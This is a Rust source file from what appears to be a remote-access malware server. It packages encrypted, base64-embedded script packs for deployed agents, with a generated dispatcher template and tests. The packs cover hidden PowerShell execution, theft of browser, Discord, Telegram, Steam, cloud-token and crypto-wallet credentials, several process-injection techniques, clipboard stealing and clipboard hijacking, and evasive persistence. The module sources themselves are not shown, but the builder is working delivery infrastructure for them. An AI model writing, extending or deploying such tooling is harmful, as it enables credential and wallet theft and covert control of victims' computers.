// src/server/depot_build.rs
//
// Default depot builder .
// BLUF: the five default dep packs (psrunner, credpack, injectionpack,
// mediapack, persistpack) are packaged natively in Rust from the source
// scripts in extensions/ - same crypto as the depot service (Depot::add),
// so no python tooling is needed at server startup. The depot is the
// at-rest store the auto-fetch/push paths resolve from; sources stay in
// extensions/ as the single source of truth and rebuilds are idempotent
// (same id+version is replaced in place).
//
// tools/build_default_depot.sh is the offline thin wrapper (shell + the F1
// packager) for hosts without a compiled server binary; the dispatcher
// template below is mirrored there - keep them in sync.
//
// Aggregate packs: the payload is ONE Rhai dispatcher script embedding
// every submodule source base64-encoded. The agent runs it through the
// "rhai" dep kind; args[0] selects the submodule (or "list"/"all") and the
// remaining args are forwarded to the submodule as its `args` array.

use std::path::{Path, PathBuf};

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use tracing::{info, warn};

use super::deps::Depot;

/// Depot autobootstrap switch (default true).
pub const ENV_DEPOT_AUTOBOOTSTRAP: &str = "RCM_DEPOT_AUTOBOOTSTRAP";
/// Dep source directory for the default build (default "extensions",
/// i.e. the in-repo source of truth when the server runs from the repo).
pub const ENV_DEPOT_SRC: &str = "RCM_DEPOT_SRC";

/// One default dep pack: identity, manifest metadata and the source files
/// (relative to the extensions dir) it bundles.
pub struct DepSpec {
    pub id: &'static str,
    pub version: &'static str,
    pub kind: &'static str,
    pub platforms: &'static [&'static str],
    pub capabilities: &'static [&'static str],
    pub files: &'static [&'static str],
    /// true = many scripts behind one dispatcher entry point; false = the
    /// single file IS the payload.
    pub aggregate: bool,
}

/// The default depot content. High-risk extension groups become deps so a
/// skeleton agent fetches them encrypted, on demand.
pub fn default_specs() -> Vec<DepSpec> {
    vec![
        DepSpec {
            id: "psrunner",
            version: "1.0.0",
            kind: "rhai",
            platforms: &["windows"],
            capabilities: &["powershell"],
            files: &["psrunner.rhai"],
            aggregate: false,
        },
        DepSpec {
            id: "credpack",
            version: "1.0.0",
            kind: "rhai",
            platforms: &["windows", "linux", "macos"],
            capabilities: &["creds"],
            files: &[
                "cred_chrome.rhai",
                "cred_firefox.rhai",
                "cred_discord.rhai",
                "cred_telegram.rhai",
                "cred_steam.rhai",
                "cred_aitools.rhai",
                "cred_cloudtokens.rhai",
                "cred_wallets.rhai",
                "cred_browsers_extra.rhai",
                "cred_sweep.rhai",
            ],
            aggregate: true,
        },
        DepSpec {
            id: "injectionpack",
            version: "1.0.0",
            kind: "rhai",
            platforms: &["windows"],
            capabilities: &["injection"],
            files: &[
                "inject_auto_stomp.rhai",
                "inject_classic.rhai",
                "inject_earlybird.rhai",
                "inject_hunter.rhai",
                "inject_module_stomping.rhai",
                "inject_remote_apc.rhai",
                "inject_remote_thread_hijack.rhai",
                "inject_self.rhai",
                "inject_spawn_advanced.rhai",
                "inject_spawn_early_bird.rhai",
            ],
            aggregate: true,
        },
        DepSpec {
            id: "mediapack",
            version: "1.0.0",
            kind: "rhai",
            platforms: &["windows", "linux", "macos"],
            capabilities: &["media", "screenshot", "clipboard"],
            files: &[
                "screenshot.rhai",
                "clipboard_thief.rhai",
                "clipboard_poison.rhai",
                "clipper.rhai",
            ],
            aggregate: true,
        },
        DepSpec {
            id: "persistpack",
            version: "1.0.0",
            kind: "rhai",
            platforms: &["windows", "linux", "macos"],
            capabilities: &["persistence"],
            files: &[
                "persistence_linux.rhai",
                "persistence_shadowscheduler.rhai",
                "persistence_windows.rhai",
                "persistence_windows_evasive.rhai",
                "persistence_windows_watchdog.rhai",
                "auto_persist.rhai",
            ],
            aggregate: true,
        },
    ]
}

/// Render the Rhai dispatcher payload for an aggregate pack. `modules` is
/// (module name, script source) pairs; sources are embedded base64-encoded
/// (base64's alphabet is string-literal safe, so no Rhai escaping issues).
pub fn render_aggregate_dispatcher(id: &str, version: &str, modules: &[(String, String)]) -> String {
    let mut entries = String::new();
    let mut names = Vec::new();
    for (name, source) in modules {
        names.push(name.clone());
        if !entries.is_empty() {
            entries.push_str(", ");
        }
        entries.push_str(&format!("\"{}\": \"{}\"", name, BASE64.encode(source)));
    }
    let listing = names.join(", ");
    let names_arr = names
        .iter()
        .map(|n| format!("\"{}\"", n))
        .collect::<Vec<_>>()
        .join(", ");
    // NOTE: mirrored in tools/build_default_depot.sh - keep in sync.
    let template = r##"// dep:__ID__ __VERSION__ - aggregate pack dispatcher (generated).
// Sources of truth: extensions/*.rhai. Do not edit the packaged copy.
// Usage from scripts: dep___ID___run("[\"<module>\", ...args]") - args[0]
// selects the module ("list" shows them, "all" runs every module), the
// rest is forwarded as the module's own `args` array.
// Modules: __LISTING__
fn __pack_js(s) {
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    return "\"" + s + "\"";
}
fn __pack_ja(a) {
    let out = "[";
    let first = true;
    for x in a {
        if !first { out += ","; }
        out += __pack_js(x);
        first = false;
    }
    return out + "]";
}
let __mods = #{ __ENTRIES__ };
let __names = [ __NAMES__ ];
fn __pack_csv(a) {
    let out = "";
    let first = true;
    for x in a {
        if !first { out += ", "; }
        out += x;
        first = false;
    }
    return out;
}
if args.len() == 0 || args[0] == "list" {
    return "dep:__ID__ modules (" + __names.len().to_string() + "): " + __pack_csv(__names);
}
let __sub = args[0];
let __rest = [];
for i in 1..args.len() { __rest.push(args[i]); }
if __sub == "all" {
    let out = "";
    for n in __names {
        let src = internal_base64_decode(__mods[n]);
        out += "== " + n + " ==\n";
        out += internal_exec_script("let args = " + __pack_ja(__rest) + ";\n" + src);
        out += "\n";
    }
    return out;
}
if __sub in __mods {
    let src = internal_base64_decode(__mods[__sub]);
    return internal_exec_script("let args = " + __pack_ja(__rest) + ";\n" + src);
}
return "Error: dep:__ID__ has no module '" + __sub + "' (have: " + __pack_csv(__names) + ")";
"##;
    template
        .replace("__ID__", id)
        .replace("__VERSION__", version)
        .replace("__LISTING__", &listing)
        .replace("__ENTRIES__", &entries)
        .replace("__NAMES__", &names_arr)
}

/// Outcome of building one pack.
#[derive(Debug, Clone, serde::Serialize)]
pub struct BuildOutcome {
    pub id: String,
    pub version: String,
    /// Ciphertext blob size in bytes (0 when skipped).
    pub size: u64,
    pub skipped: bool,
    pub note: String,
}

/// Build every default pack from `src_dir` into the depot. A pack with NO
/// sources present is skipped (not built-from-repo); a pack with SOME
/// sources missing is a hard error naming the missing files - a partial
/// pack would silently lie about its capabilities. Rebuilds replace the
/// same id@version in place (idempotent).
pub fn build_default_depot(depot: &Depot, src_dir: &Path) -> Result<Vec<BuildOutcome>, String> {
    let mut outcomes = Vec::new();
    for spec in default_specs() {
        let mut modules: Vec<(String, String)> = Vec::new();
        let mut missing: Vec<String> = Vec::new();
        for f in spec.files {
            let path = src_dir.join(f);
            match std::fs::read_to_string(&path) {
                Ok(text) => {
                    let name = f.strip_suffix(".rhai").unwrap_or(f).to_string();
                    modules.push((name, text));
                }
                Err(_) => missing.push(f.to_string()),
            }
        }
        if modules.is_empty() {
            outcomes.push(BuildOutcome {
                id: spec.id.to_string(),
                version: spec.version.to_string(),
                size: 0,
                skipped: true,
                note: format!("no sources present in {}", src_dir.display()),
            });
            continue;
        }
        if !missing.is_empty() {
            return Err(format!(
                "dep {}: missing sources in {}: {}",
                spec.id,
                src_dir.display(),
                missing.join(", ")
            ));
        }
        let payload = if spec.aggregate {
            render_aggregate_dispatcher(spec.id, spec.version, &modules)
        } else {
            modules.into_iter().next().map(|(_, s)| s).unwrap_or_default()
        };
        let manifest = depot.add(
            spec.id,
            spec.version,
            spec.kind,
            spec.platforms.iter().map(|s| s.to_string()).collect(),
            spec.capabilities.iter().map(|s| s.to_string()).collect(),
            super::deps::DEP_ABI,
            "0.1.0",
            payload.as_bytes(),
            "depot_build",
        )?;
        info!(dep_id = spec.id, size = manifest.size, "Default dep packaged");
        outcomes.push(BuildOutcome {
            id: spec.id.to_string(),
            version: spec.version.to_string(),
            size: manifest.size,
            skipped: false,
            note: format!("{} module(s)", spec.files.len()),
        });
    }
    Ok(outcomes)
}

/// Parse a strict boolean env value (same contract as the agent side).
fn parse_bool_env(name: &str, default: bool) -> Result<bool, String> {
    match std::env::var(name) {
        Ok(raw) if !raw.trim().is_empty() => match raw.trim().to_ascii_lowercase().as_str() {
            "1" | "true" | "yes" | "on" => Ok(true),
            "0" | "false" | "no" | "off" => Ok(false),
            other => Err(format!(
                "{}: value '{}' is not a boolean (use true/false)",
                name, other
            )),
        },
        _ => Ok(default),
    }
}

/// Startup entry point (server run()): bootstrap the default depot when it
/// is empty and in-repo dep sources exist. Never fatal - the depot stays
/// usable without default content; every outcome is returned for logging.
pub fn maybe_autobootstrap(depot: &Depot) -> Result<String, String> {
    if !parse_bool_env(ENV_DEPOT_AUTOBOOTSTRAP, true)? {
        return Ok(format!("disabled by {}", ENV_DEPOT_AUTOBOOTSTRAP));
    }
    let src = match std::env::var(ENV_DEPOT_SRC) {
        Ok(v) if !v.trim().is_empty() => PathBuf::from(v.trim()),
        _ => PathBuf::from("extensions"),
    };
    bootstrap_if_empty(depot, &src)
}

/// Testable core: bootstrap only when the depot index is empty.
pub fn bootstrap_if_empty(depot: &Depot, src_dir: &Path) -> Result<String, String> {
    if depot.stats().total > 0 {
        return Ok("depot not empty; bootstrap skipped".to_string());
    }
    if !src_dir.is_dir() {
        return Ok(format!(
            "dep sources {} not present; bootstrap skipped",
            src_dir.display()
        ));
    }
    let outcomes = build_default_depot(depot, src_dir)?;
    let built = outcomes.iter().filter(|o| !o.skipped).count();
    let skipped = outcomes.iter().filter(|o| o.skipped).count();
    let msg = format!(
        "bootstrapped {} default deps from {} ({} skipped)",
        built,
        src_dir.display(),
        skipped
    );
    if built == 0 {
        warn!("Depot bootstrap produced no deps: {}", msg);
    } else {
        info!("{}", msg);
    }
    Ok(msg)
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use crate::server::deps::{DepCipher, DepsSettings};

    fn test_settings(dir: &Path) -> DepsSettings {
        DepsSettings {
            depot_dir: dir.to_path_buf(),
            cipher: DepCipher::Aes256Gcm,
            master_key: [42u8; 32],
            preload: Vec::new(),
        }
    }

    /// A fake extensions tree containing every file the default specs need
    /// (tiny stand-in scripts; psrunner's marker line kept realistic).
    fn write_fake_sources(dir: &Path) {
        std::fs::create_dir_all(dir).unwrap();
        for spec in default_specs() {
            for f in spec.files {
                let body = if spec.id == "psrunner" {
                    "let line = \"powershell.exe -NoProfile -NonInteractive\";\nreturn line;"
                } else {
                    "return \"submodule ok\";"
                };
                std::fs::write(dir.join(f), body).unwrap();
            }
        }
    }

    #[test]
    fn default_specs_sources_exist_in_repo() {
        // Tests run with the crate root as CWD; extensions/ is the source
        // of truth for the default depot.
        let src = Path::new("extensions");
        assert!(src.is_dir(), "extensions/ must exist relative to crate root");
        for spec in default_specs() {
            for f in spec.files {
                assert!(src.join(f).is_file(), "{} missing for dep {}", f, spec.id);
            }
        }
    }

    #[test]
    fn dispatcher_renders_modules_and_executes() {
        let modules = vec![
            ("echo".to_string(), "return \"pong:\" + args.len().to_string();".to_string()),
            ("plain".to_string(), "return \"static\";".to_string()),
        ];
        let dispatcher = render_aggregate_dispatcher("testpack", "1.0.0", &modules);
        assert!(dispatcher.contains("dep:testpack"));
        assert!(dispatcher.contains(&BASE64.encode("return \"pong:\" + args.len().to_string();")));

        // Keep the lazy global dep manager memory-only in tests.
        std::env::set_var("RCM_DEP_MODE", "memory");
        std::env::set_var("RCM_DEP_CACHE_DIR", std::env::temp_dir().join("rcm-test-deps"));
        let mut em = crate::agent::scripting::ExtensionManager::new();
        // "list" names both modules.
        let out = em.run_script(&dispatcher, vec!["list".to_string()]);
        assert!(out.contains("echo") && out.contains("plain"), "{}", out);
        // Args are forwarded: echo sees the two trailing args.
        let out = em.run_script(
            &dispatcher,
            vec!["echo".to_string(), "a".to_string(), "b".to_string()],
        );
        assert_eq!(out, "pong:2", "{}", out);
        let out = em.run_script(&dispatcher, vec!["plain".to_string()]);
        assert_eq!(out, "static");
        // Unknown module: clear error naming the pack.
        let out = em.run_script(&dispatcher, vec!["nope".to_string()]);
        assert!(out.contains("no module 'nope'"), "{}", out);
        // "all" concatenates module outputs.
        let out = em.run_script(&dispatcher, vec!["all".to_string()]);
        assert!(out.contains("pong:") && out.contains("static"), "{}", out);
    }

    #[test]
    fn build_default_depot_packages_and_is_idempotent() {
        let depot_dir = tempfile::tempdir().unwrap();
        let src_dir = tempfile::tempdir().unwrap();
        write_fake_sources(src_dir.path());
        let depot = Depot::open(&test_settings(depot_dir.path())).unwrap();

        let outcomes = build_default_depot(&depot, src_dir.path()).unwrap();
        assert_eq!(outcomes.len(), 5);
        assert!(outcomes.iter().all(|o| !o.skipped && o.size > 0));
        assert_eq!(depot.list().len(), 5);

        // Flat F1 layout on disk.
        assert!(depot_dir.path().join("psrunner-1.0.0.dep").is_file());
        assert!(depot_dir.path().join("psrunner-1.0.0.manifest.json").is_file());
        assert!(depot_dir.path().join("index.json").is_file());

        // psrunner payload round-trips to the hidden-powershell script.
        let entry = depot.get("psrunner", "1.0.0").unwrap();
        let pt = depot.decrypt_entry(&entry).unwrap();
        let text = String::from_utf8(pt).unwrap();
        assert!(text.contains("powershell.exe -NoProfile -NonInteractive"));

        // credpack payload is the aggregate dispatcher embedding every module.
        let entry = depot.get("credpack", "1.0.0").unwrap();
        let text = String::from_utf8(depot.decrypt_entry(&entry).unwrap()).unwrap();
        assert!(text.contains("cred_sweep"));
        assert!(text.contains("internal_exec_script"));

        // Idempotent: a rebuild replaces the same id@version in place.
        build_default_depot(&depot, src_dir.path()).unwrap();
        assert_eq!(depot.list().len(), 5);
    }

    #[test]
    fn build_errors_on_partial_sources_and_skips_empty() {
        let depot_dir = tempfile::tempdir().unwrap();
        let src_dir = tempfile::tempdir().unwrap();
        // Only ONE credpack source present: partial pack must fail loudly.
        std::fs::write(src_dir.path().join("cred_chrome.rhai"), "return 1;").unwrap();
        let depot = Depot::open(&test_settings(depot_dir.path())).unwrap();
        let err = build_default_depot(&depot, src_dir.path()).unwrap_err();
        assert!(err.contains("credpack"), "{}", err);
        assert!(err.contains("cred_firefox.rhai"), "names missing files: {}", err);

        // A pack with no sources at all is skipped, not an error.
        std::fs::remove_file(src_dir.path().join("cred_chrome.rhai")).unwrap();
        let outcomes = build_default_depot(&depot, src_dir.path()).unwrap();
        assert!(outcomes.iter().all(|o| o.skipped));
        assert!(depot.list().is_empty());
    }

    #[test]
    fn psrunner_payload_executes_and_fails_cleanly_off_windows() {
        // The reference dep is the file content as-is (aggregate = false).
        let src = Path::new("extensions/psrunner.rhai");
        assert!(src.is_file());
        let script = std::fs::read_to_string(src).unwrap();
        std::env::set_var("RCM_DEP_MODE", "memory");
        std::env::set_var("RCM_DEP_CACHE_DIR", std::env::temp_dir().join("rcm-test-deps"));
        let mut em = crate::agent::scripting::ExtensionManager::new();
        // "list" works everywhere (pure string reply).
        let out = em.run_script(&script, vec!["list".to_string()]);
        assert!(out.contains("runb64"), "{}", out);
        // Missing argument: clear error.
        let out = em.run_script(&script, vec!["run".to_string()]);
        assert!(out.starts_with("Error: psrunner"), "{}", out);
        #[cfg(not(target_os = "windows"))]
        {
            // runb64 decodes fine, then the raw spawn fails cleanly on
            // Linux (no cmd.exe) instead of panicking or hanging.
            let b64 = base64::Engine::encode(
                &base64::engine::general_purpose::STANDARD,
                "Write-Output hi",
            );
            let out = em.run_script(&script, vec!["runb64".to_string(), b64]);
            assert!(out.contains("spawn failed"), "{}", out);
        }
    }

    #[test]
    fn bootstrap_only_when_empty_and_sources_present() {
        let depot_dir = tempfile::tempdir().unwrap();
        let src_dir = tempfile::tempdir().unwrap();
        write_fake_sources(src_dir.path());
        let depot = Depot::open(&test_settings(depot_dir.path())).unwrap();

        // Empty depot + sources -> build.
        let msg = bootstrap_if_empty(&depot, src_dir.path()).unwrap();
        assert!(msg.contains("bootstrapped 5"), "{}", msg);
        assert_eq!(depot.stats().total, 5);

        // Non-empty depot -> skipped.
        let msg = bootstrap_if_empty(&depot, src_dir.path()).unwrap();
        assert!(msg.contains("not empty"), "{}", msg);

        // Missing sources -> skipped, not an error.
        let depot_dir2 = tempfile::tempdir().unwrap();
        let depot2 = Depot::open(&test_settings(depot_dir2.path())).unwrap();
        let msg = bootstrap_if_empty(&depot2, Path::new("/nonexistent/extensions")).unwrap();
        assert!(msg.contains("not present"), "{}", msg);
        assert_eq!(depot2.stats().total, 0);
    }
}
